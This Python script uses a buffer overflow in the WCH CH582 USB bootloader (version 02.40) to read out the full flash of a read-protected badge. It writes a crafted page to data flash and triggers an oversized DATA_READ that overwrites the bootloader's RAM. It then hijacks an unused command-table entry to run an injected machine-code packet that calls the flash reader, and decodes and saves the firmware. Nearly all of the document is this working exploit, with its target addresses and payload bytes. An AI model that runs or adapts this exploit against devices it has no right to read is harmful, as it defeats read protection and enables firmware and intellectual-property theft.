#!/usr/bin/env python3
"""Read the whole flash of a read-protected CH582 badge through its own
bootloader (WCH ISP, BTVER 02.40), without erasing or writing code flash.

    sudo python3 read_flash.py            # badge in ISP (flashing) mode

Writes, into the current directory:
    eeprom_<uid>.bin      the data flash (32 KiB), saved before anything else
    flash_<uid>.bin       the whole flash (512 KiB) as the CPU sees it
    firmware_<uid>.bin    the firmware part of it, ready for `wchisp flash`

How it works. The bootloader refuses to read code flash, but its DATA_READ
command does not check the requested length against its 64-byte reply
buffer. A 226-byte read copies data-flash bytes, which we choose, over the
bootloader's variables in RAM. We rewrite them all with the values they
already have, except the reply pointer, which we aim at the bootloader's
command table. Writing the reply header then redirects the unused command
0xB0 into the buffer that every received packet is copied to. From then on a
0xB0 packet carries 34 bytes of code (readmem.S) that call the bootloader's
own flash reader. All of this lives in RAM and is gone at the next reset.

What it writes on the badge: one 256-byte page in a blank 4 KiB block of the
data flash, erased again at the end. The script cannot send the bootloader's
ERASE, PROGRAM or WRITE_CONFIG commands (see Isp.ALLOWED).

Every address below belongs to bootloader 02.40 on a CH582. The script stops
before changing anything if it finds another chip or bootloader version.
"""
import hashlib
import re
import struct
import sys
import time

import usb.core
import usb.util

IDENTIFY, ISP_END, ISP_KEY, READ_CONFIG = 0xA1, 0xA2, 0xA3, 0xA7
DATA_ERASE, DATA_PROGRAM, DATA_READ, READMEM = 0xA9, 0xAA, 0xAB, 0xB0
EP_OUT, EP_IN = 0x02, 0x82
BLK = 4096
FLASH_END = 0x80000
DATA_FLASH, DATA_FLASH_END, CODE_FLASH_END = 0x70000, 0x78000, 0x70000
MAGIC = b"BMX1"

# Bootloader 02.40 as it runs from RAM
REPLY_BUF = 0x20005FD0          # USB endpoint 2 IN buffer
CMD_BUF = 0x2000605C            # copy of the received packet
KEY = 0x200060A0
REPLY_PTR = 0x200060B4
CMD_TABLE = 0x20005A90          # 37 handler pointers, commands 0xA1..0xC5
OVF_START = REPLY_BUF + 6       # where DATA_READ puts its data
OVF_LEN = REPLY_PTR + 4 - OVF_START   # 226: up to and including the reply pointer
BOOT_START = bytes.fromhex("6f004000976100209381c140")   # first bytes at 0x78000

# readmem.S assembled for 0x2000605C (see build-readmem.sh)
READMEM_PACKET = bytes.fromhex(
    "b000000000000000b767002003a50706b7650020938565fd13068003eff0affc"
    "1307e003a388e1a26fd01fbe000000006ff09ffd000000000000000000000000")

# The CH582 stores each 32-bit flash word through a fixed bit mapping, the
# same for every address, and the bootloader's reader returns the stored form.
# plain = XOR of ROWS[b] for every bit b set in (stored ^ STORED_ZERO).
# A word that was never programmed is stored as ffffffff and reads a9bdf9f3.
STORED_ZERO = 0x06251443
ROWS = [0x00000002, 0x00000200, 0x00000400, 0x00000800, 0x00001000, 0x00002000,
        0x00004000, 0x00008000, 0x20000001, 0x01000000, 0x00000004, 0x00000008,
        0x00000010, 0x00000020, 0x00000040, 0x00000080, 0x08000000, 0x02000000,
        0x04000000, 0x00000100, 0x10000000, 0x20000000, 0x40000000, 0x80000040,
        0x00010000, 0x00020000, 0x00040000, 0x00080000, 0x00100000, 0x00200000,
        0x00400000, 0x00800000]
BLANK_WORD = bytes.fromhex("a9bdf9f3")


def decode(stored):
    n = len(stored) // 4
    out = []
    for (w,) in struct.iter_unpack("<I", stored[:n * 4]):
        w ^= STORED_ZERO
        p = b = 0
        while w:
            if w & 1:
                p ^= ROWS[b]
            w >>= 1
            b += 1
        out.append(p)
    return struct.pack(f"<{n}I", *out)


class Isp:
    ALLOWED = {IDENTIFY, ISP_KEY, READ_CONFIG, DATA_READ, DATA_PROGRAM, DATA_ERASE,
               READMEM}

    def __init__(self, wait_s=120):
        print(f"waiting up to {wait_s}s for the bootloader (4348:55e0 / 1a86:55e0)...")
        end = time.time() + wait_s
        dev = None
        while dev is None and time.time() < end:
            dev = (usb.core.find(idVendor=0x4348, idProduct=0x55E0)
                   or usb.core.find(idVendor=0x1A86, idProduct=0x55E0))
            if dev is None:
                time.sleep(0.05)
        if dev is None:
            sys.exit("bootloader not found: put the badge in ISP mode first")
        dev.set_configuration()
        usb.util.claim_interface(dev, 0)
        self.dev = dev

    def send(self, raw, timeout=1000):
        assert raw[0] in self.ALLOWED, f"command {raw[0]:#x} is not allowed"
        self.dev.write(EP_OUT, bytes(raw), timeout)
        return bytes(self.dev.read(EP_IN, 64, timeout))

    def setup(self):
        r = self.send(bytes([IDENTIFY, 0x12, 0, 0, 0]) + b"MCU ISP & WCH.CN")
        self.chip_id, self.dev_type = r[4], r[5]
        p = self.send([READ_CONFIG, 2, 0, 0x1F, 0])[4:]
        self.btver, self.uid = p[14:18], p[18:26]
        print(f"chip {self.chip_id:#x} type {self.dev_type:#x} bootloader "
              f"{self.btver.hex()} uid {self.uid.hex()} config {p[2:14].hex()}")
        self.send(bytes([IDENTIFY, 0x12, 0, self.chip_id, self.dev_type])
                  + b"MCU ISP & WCH.CN")
        self.send([READ_CONFIG, 2, 0, 0x1F, 0])
        s = sum(self.uid) & 0xFF
        self.key = [s] * 7 + [(s + self.chip_id) & 0xFF]
        r = self.send(bytes([ISP_KEY, 0x1E, 0]) + bytes(0x1E))
        self.key_ok = r[4] == (sum(self.key) & 0xFF)

    def xor(self, plain):
        return bytes(b ^ self.key[i % 8] for i, b in enumerate(plain))

    def read_data(self, addr, n):
        out = bytearray()
        while len(out) < n:
            k = min(0x3A, n - len(out))
            r = self.send(bytes([DATA_READ, 6, 0]) + struct.pack("<IH", addr + len(out), k))
            if r[1] not in (0, 0x82) or len(r) < 6 + k:
                raise IOError(f"data read failed at {addr + len(out):#x}: {r.hex()}")
            out += r[6:6 + k]
        return bytes(out)

    def erase_data_block(self, b):
        r = self.send(bytes([DATA_ERASE, 5, 0]) + struct.pack("<I", b * BLK) + bytes([4]),
                      timeout=5000)
        return ok(r)

    def readmem(self, addr):
        p = bytearray(READMEM_PACKET)
        p[4:8] = struct.pack("<I", addr)
        r = self.send(bytes(p))
        if len(r) != 62 or r[0] != READMEM or r[4] != 0:
            raise IOError(f"unexpected reply at {addr:#x}: {r.hex()}")
        return r[6:62]


def ok(r):
    return len(r) >= 5 and r[1] == 0 and r[4] == 0


def overflow_image(key):
    """The bytes DATA_READ will lay over 0x20005FD6..0x200060B7."""
    img = bytearray(OVF_LEN)

    def put(addr, data):
        img[addr - OVF_START:addr - OVF_START + len(data)] = data

    put(OVF_START, MAGIC)                         # rest of the reply buffer: unused
    put(0x20006054, bytes(4))                     # verify-failed latch: clear
    put(0x20006058, struct.pack("<I", 0x78))      # flash size in 4K blocks, as set at start
    cmd = bytearray(64)
    cmd[0] = 0x60        # becomes byte 1 of the 0xB0 handler pointer
    cmd[7] = 0x1E        # reply length 0x24; 0x24 - 4 = 0x20 becomes byte 3
    put(CMD_BUF, cmd)
    put(KEY, bytes(key))                          # unchanged
    put(0x200060AC, struct.pack("<I", 0))         # pending program bytes: none
    put(0x200060B0, bytes([1, 0, 1, 0]))          # "erase first" gate stays set; USB config 1
    entry = CMD_TABLE + 4 * (READMEM - 0xA1)
    put(REPLY_PTR, struct.pack("<I", entry + 1))
    return bytes(img) + b"\xff" * (256 - OVF_LEN)


def pick_block(ee):
    """A 4 KiB data-flash block that is blank, or holds only our own page."""
    ours = None
    for b in range(1, 8):
        blk = ee[b * BLK:(b + 1) * BLK]
        if blk == b"\xff" * BLK:
            return b, False
        if blk[:4] == MAGIC and blk[256:] == b"\xff" * (BLK - 256) and ours is None:
            ours = b
    return (ours, True) if ours is not None else (None, False)


def read_all(isp, label):
    out = bytearray()
    t = time.time()
    for addr in range(0, FLASH_END, 56):
        out += isp.readmem(addr)
        if addr % (56 * 512) == 0:
            print(f"\r  {label}: {addr:#07x}", end="", flush=True)
    print(f"\r  {label}: done in {time.time() - t:.1f}s      ")
    return bytes(out[:FLASH_END])


def firmware_end(flash):
    """End of the last 4 KiB block of code flash that holds anything."""
    end = 0
    for a in range(0, CODE_FLASH_END, 4):
        if flash[a:a + 4] not in (BLANK_WORD, b"\xff\xff\xff\xff"):
            end = a + 4
    return -(-end // BLK) * BLK


def main():
    isp = Isp()
    isp.setup()
    if isp.chip_id != 0x82 or isp.btver != bytes([0, 2, 4, 0]) or not isp.key_ok:
        sys.exit("not a CH582 with bootloader 02.40: the addresses used here would be "
                 "wrong. Nothing was changed.")
    uid = isp.uid.hex()

    # 1. save the data flash
    ee = isp.read_data(0, 0x8000)
    ee_file = f"eeprom_{uid}.bin"
    open(ee_file, "wb").write(ee)
    print(f"data flash saved to {ee_file}")
    b, ours = pick_block(ee)
    if b is None:
        sys.exit("no blank 4 KiB block in the data flash. Nothing was changed.")
    base = b * BLK
    print(f"using data-flash block {b} ({base:#x}), "
          + ("left over from an earlier run" if ours else "blank"))
    if ours and not isp.erase_data_block(b):
        sys.exit("could not erase the page left by an earlier run")

    # 2. put the overflow image there and check it
    img = overflow_image(isp.key)
    for off in range(0, 256, 56):
        chunk = isp.xor(img[off:off + 56])
        r = isp.send(bytes([DATA_PROGRAM, 5 + len(chunk), 0])
                     + struct.pack("<I", base + off) + b"\0" + chunk, timeout=3000)
        if not ok(r):
            isp.erase_data_block(b)
            sys.exit(f"data-flash program refused at {off:#x}: {r.hex()}")
    if isp.read_data(base, 256) != img:
        isp.erase_data_block(b)
        sys.exit("the page did not read back as written; erased it again, stopping")
    print("overflow page written and read back correctly")

    # 3. trigger, then check that 0xB0 reads flash: the bootloader starts at 0x78000
    r = isp.send(bytes([DATA_READ, 6, 0]) + struct.pack("<IH", base, OVF_LEN))
    try:
        boot = decode(isp.readmem(DATA_FLASH_END))
    except (usb.core.USBError, IOError) as e:
        sys.exit(f"the read command did not answer ({e}). Code flash was not touched. "
                 "Unplug the badge, enter ISP mode and run again: the next run erases "
                 "the data-flash page first.")
    if not boot.startswith(BOOT_START):
        isp.erase_data_block(b)
        sys.exit(f"unexpected data at 0x78000 ({boot[:12].hex()}); erased the "
                 "data-flash page, stopping")

    # 4. read everything, twice
    first = read_all(isp, "pass 1")
    second = read_all(isp, "pass 2")
    same = first == second
    print("both passes identical" if same else "!! the two passes differ: do not "
          "trust this read, run it again")
    flash = bytearray(decode(first))
    flash[DATA_FLASH:DATA_FLASH_END] = ee          # as it was before we touched it

    # 5. put our data-flash block back to blank
    if isp.erase_data_block(b) and isp.read_data(base, 256) == b"\xff" * 256:
        print("data-flash page erased again; data flash is as it was")
    else:
        print(f"!! could not confirm that data-flash block {b} is erased; "
              f"{ee_file} holds its original content")

    # 6. write the files
    if not same:
        sys.exit(1)
    end = firmware_end(flash)
    files = {f"flash_{uid}.bin": bytes(flash), f"firmware_{uid}.bin": bytes(flash[:end])}
    for name, data in files.items():
        open(name, "wb").write(data)
    for name in (*files, ee_file):
        data = open(name, "rb").read()
        print(f"{hashlib.sha256(data).hexdigest()}  {name}  ({len(data)} bytes)")
    libs = re.findall(rb"CH58x_BLE_LIB_V[0-9.]+", bytes(flash[:end]))
    print("Bluetooth library string:", max(libs, key=len).decode() if libs else "not found")
    print("the badge is still in the bootloader: unplug it or press reset to restart it")


if __name__ == "__main__":
    main()
